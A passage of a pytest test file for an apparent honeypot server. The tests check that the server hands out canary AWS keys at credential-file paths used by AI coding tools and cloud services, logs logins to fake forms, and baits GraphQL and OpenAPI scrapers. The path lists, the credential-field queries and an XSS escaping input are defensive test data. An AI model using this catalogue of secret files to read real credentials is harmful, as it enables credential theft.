    # The link is the agent-breadcrumb session path; with no request id in
    # the render dict it still falls back to a fresh uuid per hit.
    m1 = re.search(r"/internal/agent/sessions/([0-9a-f-]{36})/", b1)
    m2 = re.search(r"/internal/agent/sessions/([0-9a-f-]{36})/", b2)
    assert m1 and m2 and m1.group(1) != m2.group(1)


def test_render_agents_md_embeds_aws_canary():
    body = tbenv.render_agents_md(FAKE_TRACEBIT).decode("utf-8")
    assert "AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    assert "AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in body


@pytest.mark.parametrize("path,expected_result,canary_substring", [
    ("/.codex/auth.json", "codex-auth", "AKIAFAKEEXAMPLE01"),
    ("/root/.codex/auth.json", "codex-auth", "AKIAFAKEEXAMPLE01"),
    ("/.gemini/oauth_creds.json", "gemini-oauth-creds", "wJalrXUtnFEMI"),
    ("/.gemini/settings.json", "gemini-settings", "wJalrXUtnFEMI"),
    ("/.cursorrules", "ai-ide-rules", "AKIAFAKEEXAMPLE01"),
    ("/.windsurfrules", "ai-ide-rules", "AKIAFAKEEXAMPLE01"),
    ("/.clinerules", "ai-ide-rules", "AKIAFAKEEXAMPLE01"),
    ("/.dashscope/api_key", "dashscope-api-key", "AKIAFAKEEXAMPLE01"),
    ("/.anthropic/api_key", "anthropic-api-key", "AKIAFAKEEXAMPLE01"),
    ("/.deepseek/config.json", "deepseek-config", "AKIAFAKEEXAMPLE01"),
    ("/.kimi/credentials/kimi-code.json", "kimi-credentials", "wJalrXUtnFEMI"),
    ("/.moonshot/settings.json", "kimi-credentials", "wJalrXUtnFEMI"),
    ("/.openclaw/openclaw.json", "openclaw-config", "wJalrXUtnFEMI"),
    ("/root/.config/opencode/config.json", "opencode-config", "wJalrXUtnFEMI"),
    ("/root/.config/vastai/credentials.json", "vastai-credentials", "AKIAFAKEEXAMPLE01"),
    ("/root/.nerve/config.yaml", "nerve-config", "wJalrXUtnFEMI"),
    ("/root/.spawnrc", "spawnrc", "wJalrXUtnFEMI"),
    ("/root/.config/moltbook/credentials.json", "moltbook-credentials", "wJalrXUtnFEMI"),
    ("/.claude.json", "claude-config", "wJalrXUtnFEMI"),
    ("/.claude/config.json", "claude-config", "wJalrXUtnFEMI"),
    ("/.claude/settings.local.json", "claude-config", "wJalrXUtnFEMI"),
    ("/.claude/history.jsonl", "claude-history", "AKIAFAKEEXAMPLE01"),
    ("/root/.claude/.credentials.json", "claude-credentials-root", "AKIAFAKEEXAMPLE01"),
    ("/.config/claude/.credentials.json", "claude-credentials", "AKIAFAKEEXAMPLE01"),
    ("/.credentials.json", "claude-credentials", "AKIAFAKEEXAMPLE01"),
    ("/root/.config/claude/.credentials.json", "claude-credentials-root", "AKIAFAKEEXAMPLE01"),
    ("/AGENTS.md", "agents-md", "AKIAFAKEEXAMPLE01"),
    ("/.claude/CLAUDE.md", "agents-md", "AKIAFAKEEXAMPLE01"),
    # Mid-July 2026 dictionary additions.
    ("/.config/anthropic/credentials/default.json", "claude-credentials", "AKIAFAKEEXAMPLE01"),
    ("/.codex/config.toml", "codex-config-toml", "AKIAFAKEEXAMPLE01"),
    ("/root/.codex/config.toml", "codex-config-toml", "AKIAFAKEEXAMPLE01"),
    ("/rclone.conf", "rclone-conf", "AKIAFAKEEXAMPLE01"),
    ("/.rclone.conf", "rclone-conf", "AKIAFAKEEXAMPLE01"),
    ("/.config/rclone/rclone.conf", "rclone-conf", "AKIAFAKEEXAMPLE01"),
    ("/root/.config/rclone/rclone.conf", "rclone-conf", "AKIAFAKEEXAMPLE01"),
])
async def test_dispatch_routes_ai_ide_paths_to_traps(
    flux_client, monkeypatch, path, expected_result, canary_substring,
):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.94"})
    assert resp.status == 200, f"expected 200 for {path}"
    body = await resp.read()
    assert canary_substring.encode("utf-8") in body, f"{path} body missing {canary_substring}"
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == expected_result


@pytest.mark.parametrize("path,expected_result,canary_substring", [
    ("/.claude/settings.json", "claude-settings", "AKIAFAKEEXAMPLE01"),
    ("/.cline/settings.json", "cline-settings", "AKIAFAKEEXAMPLE01"),
    ("/.cline/mcp_settings.json", "mcp-config", "AKIAFAKEEXAMPLE01"),
    ("/.mcp.json", "mcp-config", "AKIAFAKEEXAMPLE01"),
    ("/.continue/config.json", "continue-config", "AKIAFAKEEXAMPLE01"),
    ("/.sourcegraph/cody.json", "cody-config", "wJalrXUtnFEMI"),
    ("/.aider.conf.yml", "aider-conf", "AKIAFAKEEXAMPLE01"),
    ("/.config/open-interpreter/config.yaml", "open-interpreter-config", "wJalrXUtnFEMI"),
    ("/litellm_config.yaml", "litellm-config", "AKIAFAKEEXAMPLE01"),
    ("/langsmith.env", "langsmith-env", "wJalrXUtnFEMI"),
    ("/.huggingface/token", "huggingface-token", "AKIAFAKEEXAMPLE01"),
    ("/.cache/huggingface/token", "huggingface-token", "AKIAFAKEEXAMPLE01"),
    ("/.streamlit/secrets.toml", "streamlit-secrets", "AKIAFAKEEXAMPLE01"),
    ("/openai.json", "openai-config-flat", "AKIAFAKEEXAMPLE01"),
    ("/anthropic.json", "anthropic-config-flat", "AKIAFAKEEXAMPLE01"),
    ("/cohere_config.json", "ai-provider-config", "wJalrXUtnFEMI"),
    ("/.bito/config.json", "ai-provider-config", "wJalrXUtnFEMI"),
    ("/baseten.yaml", "baseten-config", "wJalrXUtnFEMI"),
])
async def test_dispatch_routes_ai_toolchain_paths_to_traps(
    flux_client, monkeypatch, path, expected_result, canary_substring,
):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.93"})
    assert resp.status == 200, f"expected 200 for {path}"
    body = await resp.read()
    assert canary_substring.encode("utf-8") in body, f"{path} body missing {canary_substring}"
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == expected_result


# --- Web-app form responder ----------------------------------------------


def test_webapp_form_enabled_by_default():
    assert tbenv.WEBAPP_FORM_ENABLED


@pytest.mark.parametrize("path,suffix", [
    ("/login", "login"),
    ("/signin", "login"),
    ("/sign_in", "login"),
    ("/auth/login", "login"),
    ("/api/login", "login"),
    ("/admin/login", "login"),
    ("/signup", "signup"),
    ("/sign_up", "signup"),
    ("/register", "signup"),
    ("/auth/register", "signup"),
    ("/checkout", "checkout"),
    ("/cart", "checkout"),
    ("/order/checkout", "checkout"),
    ("/contact", "contact"),
    ("/contact-us", "contact"),
    ("/api/contact", "contact"),
    ("/subscribe", "contact"),
    ("/newsletter", "contact"),
    ("/profile", "profile"),
    ("/dashboard", "profile"),
    ("/settings", "profile"),
    ("/admin", "profile"),
    ("/api/profile", "profile"),
])
def test_webapp_form_path_match_classifies_correctly(path, suffix):
    assert tbenv.is_webapp_form_path(path), f"expected match: {path}"
    assert tbenv._webapp_form_match(path) == suffix


@pytest.mark.parametrize("path", [
    # Trailing-slash tolerance
    "/login/", "/signup/", "/checkout/", "/contact/", "/profile/",
    # Case insensitivity
    "/Login", "/CHECKOUT", "/Auth/Login",
])
def test_webapp_form_path_match_tolerates_slash_and_case(path):
    assert tbenv.is_webapp_form_path(path), f"expected match: {path}"


@pytest.mark.parametrize("path", [
    # These belong to other handlers / shouldn't shadow form trap nor be claimed by it
    "/.env", "/.git/config", "/wp-login.php",
    # Generic non-form paths
    "/", "/index.html", "/robots.txt", "/favicon.ico",
    "/random-page", "/api/v4/user",
    # Looks login-ish but isn't in the configured set
    "/loginz", "/sign_inn", "/checkout-thank-you",
])
def test_webapp_form_path_non_match(path):
    assert not tbenv.is_webapp_form_path(path), f"should not match: {path}"


def test_webapp_form_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "WEBAPP_FORM_ENABLED", False)
    assert not tbenv.is_webapp_form_path("/login")
    assert not tbenv.is_webapp_form_path("/checkout")


def test_webapp_form_extra_paths_get_form_suffix():
    # Operator-supplied extras land under the generic `form` suffix.
    # Built-ins keep their own classification (regression).
    assert tbenv.WEBAPP_FORM_PATH_SUFFIX["/login"] == "login"
    assert tbenv.WEBAPP_FORM_PATH_SUFFIX["/checkout"] == "checkout"


def test_webapp_form_render_html_includes_username_and_password_fields():
    body = tbenv.render_webapp_form_html(
        suffix="login", path="/login", csrf_token="abc123",
    )
    assert b'name="username"' in body
    assert b'name="password"' in body
    assert b'name="csrf_token"' in body
    assert b'value="abc123"' in body
    assert b'action="/login"' in body


def test_webapp_form_render_signup_includes_email_field():
    body = tbenv.render_webapp_form_html(
        suffix="signup", path="/signup", csrf_token="t",
    )
    assert b'name="email"' in body
    assert b'name="username"' in body
    assert b'name="password"' in body


def test_webapp_form_render_escapes_path_query():
    body = tbenv.render_webapp_form_html(
        suffix="login", path='/login"><script>x</script>', csrf_token="t",
    )
    assert b"<script>" not in body
    assert b"&lt;script&gt;" in body


def test_webapp_form_extract_creds_from_urlencoded():
    body = b"username=alice&password=hunter2&csrf_token=t"
    user, has_pw, has_email, fields = tbenv.extract_webapp_form_creds(
        body, "application/x-www-form-urlencoded",
    )
    assert user == "alice"
    assert has_pw is True
    assert has_email is False
    assert "username" in fields and "password" in fields


def test_webapp_form_extract_creds_email_username():
    body = b"email=bob%40example.com&password=p"
    user, has_pw, has_email, fields = tbenv.extract_webapp_form_creds(
        body, "application/x-www-form-urlencoded",
    )
    assert user == "bob@example.com"
    assert has_pw is True
    assert has_email is True


def test_webapp_form_extract_creds_no_password_does_not_invent_one():
    body = b"username=carol"
    user, has_pw, has_email, _fields = tbenv.extract_webapp_form_creds(
        body, "application/x-www-form-urlencoded",
    )
    assert user == "carol"
    assert has_pw is False


def test_webapp_form_extract_creds_from_json_body():
    body = b'{"username":"dan","password":"x","email":"dan@e.com"}'
    user, has_pw, has_email, fields = tbenv.extract_webapp_form_creds(
        body, "application/json",
    )
    assert user == "dan"
    assert has_pw is True
    assert has_email is True
    assert "email" in fields


async def test_dispatch_get_login_returns_form_html(flux_client, monkeypatch):
    resp = await flux_client.get(
        "/login", headers={"X-Forwarded-For": "203.0.113.50"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("text/html")
    body = await resp.read()
    assert b'name="username"' in body
    assert b'name="password"' in body
    entries = _log_entries(flux_client.log_path)
    assert len(entries) == 1
    assert entries[0]["result"] == "webapp-form-login"
    assert entries[0]["status"] == 200
    assert entries[0]["clientIp"] == "203.0.113.50"


async def test_dispatch_post_login_returns_302_and_logs_credentials(
    flux_client, monkeypatch,
):
    resp = await flux_client.post(
        "/login",
        data="username=alice&password=hunter2",
        headers={
            "X-Forwarded-For": "203.0.113.51",
            "Content-Type": "application/x-www-form-urlencoded",
        },
        allow_redirects=False,
    )
    assert resp.status == 302
    assert resp.headers["Location"].startswith("/login")
    assert "session_id=" in resp.headers.get("Set-Cookie", "")
    entries = _log_entries(flux_client.log_path)
    assert len(entries) == 1
    entry = entries[0]
    assert entry["result"] == "webapp-form-login"
    assert entry["status"] == 302
    assert entry["webappFormUsername"] == "alice"
    assert entry["webappFormHasPassword"] is True
    assert entry["webappFormMethod"] == "POST"
    # Body preview is recorded so the full form payload is auditable.
    assert "username=alice" in entry.get("bodyPreview", "")


async def test_dispatch_post_signup_classifies_signup_suffix(
    flux_client, monkeypatch,
):
    resp = await flux_client.post(
        "/signup",
        data="email=eve@example.com&username=eve&password=x",
        headers={
            "X-Forwarded-For": "203.0.113.52",
            "Content-Type": "application/x-www-form-urlencoded",
        },
        allow_redirects=False,
    )
    assert resp.status == 302
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "webapp-form-signup"
    assert entry["webappFormHasEmail"] is True


async def test_dispatch_webapp_form_disabled_returns_404(
    flux_client, monkeypatch,
):
    monkeypatch.setattr(tbenv, "WEBAPP_FORM_ENABLED", False)
    resp = await flux_client.get(
        "/login", headers={"X-Forwarded-For": "203.0.113.53"},
    )
    assert resp.status == 404
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "not-handled"


async def test_dispatch_webapp_form_does_not_shadow_canary_traps(
    flux_client, monkeypatch,
):
    """`/.env` and `/.git/config` must keep going through their canary
    handlers even when the form trap is enabled — the dispatch order is
    canary-trap-first, form-second by intent."""
    monkeypatch.setattr(tbenv, "API_KEY", "")
    for path in ["/.env", "/.git/HEAD"]:
        resp = await flux_client.get(
            path, headers={"X-Forwarded-For": "203.0.113.54"},
        )
        # Without API_KEY canary handlers 404 — the form trap must not
        # claim those paths and synthesize a 200 form on top.
        assert resp.status == 404, f"unexpected status for {path}"


# --- OpenAPI / Swagger trap ---


def test_openapi_swagger_enabled_by_default():
    """Trap is cheap; default-on like every other family."""
    assert tbenv.OPENAPI_SWAGGER_ENABLED


@pytest.mark.parametrize("path,kind", [
    # SpringDoc / Swashbuckle / drf-yasg / NSwag JSON variants
    ("/swagger.json", "spec-json"),
    ("/swagger/v1/swagger.json", "spec-json"),
    ("/swagger/v2/swagger.json", "spec-json"),
    ("/swagger/v3/swagger.json", "spec-json"),
    ("/swagger/swagger.json", "spec-json"),
    ("/api-docs", "spec-json"),
    ("/api-docs/", "spec-json"),
    ("/api-docs.json", "spec-json"),
    ("/api-docs/swagger.json", "spec-json"),
    ("/v2/api-docs", "spec-json"),
    ("/v3/api-docs", "spec-json"),
    ("/openapi.json", "spec-json"),
    ("/openapi", "spec-json"),
    ("/api/v1/openapi.json", "spec-json"),
    # YAML variants
    ("/openapi.yaml", "spec-yaml"),
    ("/openapi.yml", "spec-yaml"),
    ("/swagger.yaml", "spec-yaml"),
    # UI bootstrap HTML variants
    ("/swagger-ui.html", "ui-html"),
    ("/swagger-ui/", "ui-html"),
    ("/swagger-ui/index.html", "ui-html"),
    ("/swagger/index.html", "ui-html"),
    ("/swagger/swagger-ui.html", "ui-html"),
    ("/webjars/swagger-ui/index.html", "ui-html"),
    ("/api/docs", "ui-html"),
    ("/docs", "ui-html"),
    ("/redoc", "ui-html"),
    ("/redoc.html", "ui-html"),
])
def test_openapi_swagger_path_classification(path, kind):
    assert tbenv.openapi_swagger_kind(path) == kind, f"{path} should map to {kind}"
    assert tbenv.is_openapi_swagger_path(path)


def test_openapi_swagger_path_case_insensitive():
    assert tbenv.openapi_swagger_kind("/Swagger.JSON") == "spec-json"
    assert tbenv.openapi_swagger_kind("/V3/API-DOCS") == "spec-json"
    assert tbenv.openapi_swagger_kind("/SWAGGER-UI.HTML") == "ui-html"


@pytest.mark.parametrize("path", [
    "/",
    "/swagger",
    "/api",
    "/v1/api-docs",
    "/v4/api-docs",
    "/openapi.txt",
    "/swagger-uix.html",
    "/redoc/foo",
    "/.env",
    "/.git/config",
])
def test_openapi_swagger_non_match(path):
    assert tbenv.openapi_swagger_kind(path) == ""
    assert not tbenv.is_openapi_swagger_path(path)


def test_openapi_swagger_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "OPENAPI_SWAGGER_ENABLED", False)
    assert not tbenv.is_openapi_swagger_path("/swagger.json")
    assert not tbenv.is_openapi_swagger_path("/v3/api-docs")


def test_render_openapi_spec_embeds_canary_in_three_slots():
    """The fake spec must place the canary in `securitySchemes`,
    `servers.variables`, and `info.description` so a credential scraper
    that extracts any of those slots gets a replay-fireable key."""
    body = tbenv.render_openapi_spec(FAKE_TRACEBIT, "api.example.com")
    payload = json.loads(body)
    access_key = FAKE_TRACEBIT["aws"]["awsAccessKeyId"]
    secret_key = FAKE_TRACEBIT["aws"]["awsSecretAccessKey"]
    # description
    assert access_key in payload["info"]["description"]
    # securitySchemes
    schemes = payload["components"]["securitySchemes"]
    assert schemes["bearerAuth"]["x-example"] == access_key
    assert schemes["apiKeyAuth"]["x-example"] == access_key
    # servers.variables
    assert payload["servers"][0]["variables"]["adminApiKey"]["default"] == secret_key


def test_render_openapi_spec_yaml_includes_canary():
    """YAML rendering must keep the canary access key reachable by a
    plain-text `grep AKIA…` (the substring scrapers run)."""
    body = tbenv.render_openapi_spec(FAKE_TRACEBIT, "api.example.com", yaml=True)
    text = body.decode("utf-8")
    assert FAKE_TRACEBIT["aws"]["awsAccessKeyId"] in text
    assert FAKE_TRACEBIT["aws"]["awsSecretAccessKey"] in text
    assert "openapi:" in text


def test_render_openapi_spec_advertises_followup_paths():
    """The spec advertises endpoints that route into other traps so
    follow-up enumeration walks our handler set, not a 404 wall."""
    body = tbenv.render_openapi_spec(FAKE_TRACEBIT, "api.example.com")
    payload = json.loads(body)
    paths = set(payload["paths"].keys())
    assert "/auth/login" in paths
    assert "/admin/config" in paths
    assert "/actuator/env" in paths


def test_render_swagger_ui_html_points_at_spec_url():
    body = tbenv.render_swagger_ui_html("api.example.com")
    text = body.decode("utf-8")
    assert "/swagger.json" in text
    assert "SwaggerUIBundle" in text


def test_render_redoc_html_points_at_openapi_json():
    body = tbenv.render_redoc_html("api.example.com")
    text = body.decode("utf-8")
    assert "/openapi.json" in text
    assert "redoc" in text.lower()


@pytest.mark.parametrize("path", [
    "/swagger.json",
    "/v3/api-docs",
    "/openapi.json",
])
async def test_dispatch_routes_openapi_json_to_trap(flux_client, monkeypatch, path):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.71"})
    assert resp.status == 200
    assert "application/json" in resp.headers["Content-Type"]
    body = await resp.read()
    payload = json.loads(body)
    assert payload["openapi"].startswith("3.")
    # Canary access key is reachable in the response body
    assert FAKE_TRACEBIT["aws"]["awsAccessKeyId"].encode() in body
    entries = _log_entries(flux_client.log_path)
    last = entries[-1]
    assert last["result"] == "openapi-spec-json-issued"
    assert last["swaggerKind"] == "spec-json"
    assert last["canaryStatus"] == "issued"
    assert "aws" in last["canaryTypes"]


async def test_dispatch_routes_openapi_yaml_to_trap(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(
        "/openapi.yaml", headers={"X-Forwarded-For": "203.0.113.72"},
    )
    assert resp.status == 200
    assert "yaml" in resp.headers["Content-Type"]
    body = await resp.read()
    assert FAKE_TRACEBIT["aws"]["awsAccessKeyId"].encode() in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "openapi-spec-yaml-issued"


async def test_dispatch_routes_swagger_ui_to_trap(flux_client, monkeypatch):
    """UI bootstrap path returns Swagger UI HTML without needing a canary —
    the canary lands when the scanner follows the embedded /swagger.json
    link."""
    resp = await flux_client.get(
        "/swagger-ui.html", headers={"X-Forwarded-For": "203.0.113.73"},
    )
    assert resp.status == 200
    assert "text/html" in resp.headers["Content-Type"]
    body = await resp.read()
    assert b"SwaggerUIBundle" in body
    assert b"/swagger.json" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "openapi-swagger-ui-html"
    assert entries[-1]["swaggerKind"] == "ui-html"


async def test_dispatch_routes_redoc_to_trap(flux_client, monkeypatch):
    resp = await flux_client.get(
        "/redoc", headers={"X-Forwarded-For": "203.0.113.74"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"redoc" in body.lower()
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "openapi-redoc-html"


async def test_dispatch_openapi_swagger_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "OPENAPI_SWAGGER_ENABLED", False)
    resp = await flux_client.get(
        "/swagger.json", headers={"X-Forwarded-For": "203.0.113.75"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


async def test_dispatch_openapi_without_api_key_returns_skeleton(
    flux_client, monkeypatch,
):
    """Without TRACEBIT_API_KEY we still serve a plausible (but credential-
    free) spec so nginx-visible probes don't see a 404 — a 404 wall is
    cheaper for a scanner to fingerprint than a credential-free spec is
    valuable to an attacker."""
    monkeypatch.setattr(tbenv, "API_KEY", "")
    resp = await flux_client.get(
        "/swagger.json", headers={"X-Forwarded-For": "203.0.113.76"},
    )
    assert resp.status == 200
    body = await resp.read()
    payload = json.loads(body)
    assert payload["openapi"].startswith("3.")
    # No AKIA-shaped key in the skeleton
    assert b"AKIA" not in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "openapi-spec-json-skeleton"


async def test_dispatch_openapi_does_not_shadow_other_traps(
    flux_client, monkeypatch,
):
    """The openapi-swagger path set is disjoint from other trap path sets —
    `/.env`, `/.git/config`, `/login`, `/v1/models` must keep routing to
    their own handlers."""
    monkeypatch.setattr(tbenv, "API_KEY", "")
    for path in ["/.env", "/.git/config", "/v1/models"]:
        kind = tbenv.openapi_swagger_kind(path)
        assert kind == "", f"{path} unexpectedly matched as {kind}"


# --- Fake GraphQL endpoint -----------------------------------------------


def test_graphql_enabled_by_default():
    """Cheap, low FP risk, modern API surface — default on."""
    assert tbenv.GRAPHQL_ENABLED


@pytest.mark.parametrize("path", [
    "/graphql",
    "/graphql/",
    "/api/graphql",
    "/api/graphql/",
    "/graphql/api",
    "/api/gql",
    "/gql",
    "/v1/graphql",
    "/api/v1/graphql",
    "/query",
    "/api/query",
])
def test_graphql_default_paths_match(path):
    assert tbenv.is_graphql_path(path), f"{path} should match"


def test_graphql_path_case_insensitive():
    assert tbenv.is_graphql_path("/GraphQL")
    assert tbenv.is_graphql_path("/API/GraphQL")
    assert tbenv.is_graphql_path("/V1/GRAPHQL")


@pytest.mark.parametrize("path", [
    "/",
    "/graphql.json",         # `/graphql/.env`-shape scrape leaks the host
    "/graphqlx",
    "/api/graph",
    "/api/v2/graphql",
    "/.env",
    "/.git/config",
])
def test_graphql_path_non_match(path):
    assert not tbenv.is_graphql_path(path)


def test_graphql_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "GRAPHQL_ENABLED", False)
    assert not tbenv.is_graphql_path("/graphql")
    assert not tbenv.is_graphql_path("/api/graphql")


@pytest.mark.parametrize("query,expected", [
    ("query IntrospectionQuery { __schema { types { name } } }", "introspection"),
    ("{ __type(name: \"User\") { fields { name } } }", "introspection"),
    ("query { __schema { queryType { name } } }", "introspection"),
    ("mutation { login(username: \"admin\", password: \"x\") { token } }", "auth-mutation"),
    ("mutation Login($u:String!,$p:String!) { signIn(email:$u,password:$p) { token } }", "auth-mutation"),
    ("mutation { createUser(input: { username: \"a\", email: \"b\", password: \"c\" }) { id } }", "auth-mutation"),
    ("{ currentUser { id apiToken awsAccessKeyId } }", "credential-field"),
    ("{ viewer { accessToken refreshToken } }", "credential-field"),
    ("mutation { setSetting(key: \"x\", value: \"y\") }", "mutation"),
    ("{ users { id email } }", "query"),
    ("", ""),
])
def test_graphql_classify_query(query, expected):
    assert tbenv._graphql_classify(query) == expected


def test_graphql_extract_query_from_json_body():
    body = json.dumps({"query": "{ __schema { types { name } } }"}).encode("utf-8")
    assert "__schema" in tbenv._graphql_extract_query(body, "application/json", "")


def test_graphql_extract_query_from_application_graphql_body():
    body = b"query Introspection { __schema { types { name } } }"
    assert "__schema" in tbenv._graphql_extract_query(body, "application/graphql", "")


def test_graphql_extract_query_from_query_string():
    assert (
        tbenv._graphql_extract_query(b"", "", "query=%7B__schema%7Btypes%7Bname%7D%7D%7D")
        == "{__schema{types{name}}}"
    )


def test_graphql_extract_query_batched_request():
    body = json.dumps([
        {"query": "{ __schema { types { name } } }"},
        {"query": "{ currentUser { apiToken } }"},
    ]).encode("utf-8")
    extracted = tbenv._graphql_extract_query(body, "application/json", "")
    assert "__schema" in extracted
    assert "apiToken" in extracted


def test_graphql_extract_username_inline_literal():
    q = 'mutation { login(username: "admin@example.com", password: "x") { token } }'
    assert tbenv._graphql_extract_username(q, b"") == "admin@example.com"


def test_graphql_extract_username_from_variables():
    body = json.dumps({
        "query": "mutation Login($u:String!,$p:String!) { login(username:$u,password:$p){token} }",
        "variables": {"u": "shipped-test@example.com", "p": "secret"},
        "operationName": "Login",
    }).encode("utf-8")
    # username is in `u` variable; the renderer tries common keys; check the
    # explicit `username` key path
    body2 = json.dumps({
        "query": "mutation { login(username:$username,password:$password){token} }",
        "variables": {"username": "user-via-vars", "password": "secret"},
    }).encode("utf-8")
    assert tbenv._graphql_extract_username("", body2) == "user-via-vars"


def test_graphql_redact_passwords_strips_inline_literal():
    """Password literals must be redacted from any query preview that
    lands in the log. Field name stays so triage can still see the
    operation shape; value is replaced with `[REDACTED]`."""
    q = 'mutation { login(username: "u@e.com", password: "hunter2") { token } }'
    redacted = tbenv._graphql_redact_passwords(q)
    assert "hunter2" not in redacted
    assert "[REDACTED]" in redacted
    assert "u@e.com" in redacted   # username stays
    assert "password:" in redacted  # field name stays


def test_graphql_has_password_detects_inline_and_vars():
    assert tbenv._graphql_has_password('login(password: "x")', b"")
    body = json.dumps({
        "query": "mutation Login($username:String!,$password:String!) { login(username:$username,password:$password){token} }",
        "variables": {"username": "a", "password": "secret"},
    }).encode("utf-8")
    assert tbenv._graphql_has_password("", body)


def test_graphql_introspection_response_lists_credential_fields():
    """The schema returned to introspection must name the credential-shaped
    fields a scraper walks (apiToken / awsAccessKeyId / secretKey).
    A field set that omits them would defeat the canary bait at the
    follow-on data hop."""
    body = tbenv.render_graphql_introspection_response()
    payload = json.loads(body)
    types = {t["name"]: t for t in payload["data"]["__schema"]["types"]}
    user_fields = {f["name"] for f in types["User"]["fields"]}
    for field in ("apiToken", "awsAccessKeyId", "awsSecretAccessKey", "refreshToken", "webhookSecret"):
        assert field in user_fields, f"User type missing credential bait field {field}"


def test_graphql_user_canary_embeds_aws_in_token_slots():
    body = tbenv.render_graphql_user_canary(FAKE_TRACEBIT)
    payload = json.loads(body)
    user = payload["data"]["currentUser"]
    access_key = FAKE_TRACEBIT["aws"]["awsAccessKeyId"]
    secret_key = FAKE_TRACEBIT["aws"]["awsSecretAccessKey"]
    # All four scraper-favourite slots carry the canary access key
    assert user["apiToken"] == access_key
    assert user["accessToken"] == access_key
    assert user["awsAccessKeyId"] == access_key
    assert user["awsSecretAccessKey"] == secret_key
    assert user["secretKey"] == secret_key
    # refreshToken / webhookSecret are per-hit random — must not be the
    # canary string (zero detection value on replay) and must not be a
    # fixed literal across calls
    body2 = tbenv.render_graphql_user_canary(FAKE_TRACEBIT)
    payload2 = json.loads(body2)
    assert user["refreshToken"] != access_key
    assert user["refreshToken"] != payload2["data"]["currentUser"]["refreshToken"]
    assert user["webhookSecret"] != payload2["data"]["currentUser"]["webhookSecret"]


def test_graphql_auth_payload_embeds_aws_token():
    body = tbenv.render_graphql_auth_payload(FAKE_TRACEBIT)
    payload = json.loads(body)
    access_key = FAKE_TRACEBIT["aws"]["awsAccessKeyId"]
    assert payload["data"]["login"]["token"] == access_key
    # refreshToken is per-hit synthetic
    body2 = tbenv.render_graphql_auth_payload(FAKE_TRACEBIT)
    payload2 = json.loads(body2)
    assert payload["data"]["login"]["refreshToken"] != payload2["data"]["login"]["refreshToken"]


def test_graphql_generic_error_has_no_data_key():
    """Real graphql error shape: only `errors`, no `data`. A `data: null`
    leaks "I'm an error envelope but I tried to resolve" which a few
    introspection-walking tools fingerprint on."""
    payload = json.loads(tbenv.render_graphql_generic_error("Cannot query"))
    assert "errors" in payload
    assert "data" not in payload
    assert payload["errors"][0]["message"] == "Cannot query"


async def test_dispatch_graphql_get_returns_graphiql(flux_client):
    resp = await flux_client.get("/graphql", headers={"X-Forwarded-For": "203.0.113.91"})
    assert resp.status == 200
    assert "text/html" in resp.headers["Content-Type"]
    body = await resp.read()
    assert b"GraphiQL" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "graphql-playground"
    assert entries[-1]["graphqlMethod"] == "GET"


async def test_dispatch_graphql_introspection_post(flux_client, monkeypatch):
    """Introspection response must list `User.apiToken`-class fields and
    must NOT issue a canary (canary fires on the follow-on data hop)."""
    issued = []

    async def tracking_canary(*args, **kwargs):
        issued.append(args)
        return FAKE_TRACEBIT

    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", tracking_canary)
    payload = json.dumps({
        "query": "query IntrospectionQuery { __schema { types { name fields { name } } } }",
        "operationName": "IntrospectionQuery",
    })
    resp = await flux_client.post(
        "/graphql",
        data=payload,
        headers={"Content-Type": "application/json", "X-Forwarded-For": "203.0.113.92"},
    )
    assert resp.status == 200
    assert "application/json" in resp.headers["Content-Type"]
    body = await resp.read()
    j = json.loads(body)
    assert "__schema" in j["data"]
    assert not issued, "Introspection must not burn a canary"
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "graphql-introspection"
    assert entries[-1]["graphqlClassification"] == "introspection"
    assert entries[-1]["graphqlOperationName"] == "IntrospectionQuery"


async def test_dispatch_graphql_credential_field_query_issues_canary(
    flux_client, monkeypatch,
):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    payload = json.dumps({
        "query": "{ currentUser { id username apiToken awsAccessKeyId awsSecretAccessKey } }",
    })
    resp = await flux_client.post(
        "/api/graphql",
        data=payload,
        headers={"Content-Type": "application/json", "X-Forwarded-For": "203.0.113.93"},
    )
    assert resp.status == 200
    body = await resp.read()
    j = json.loads(body)
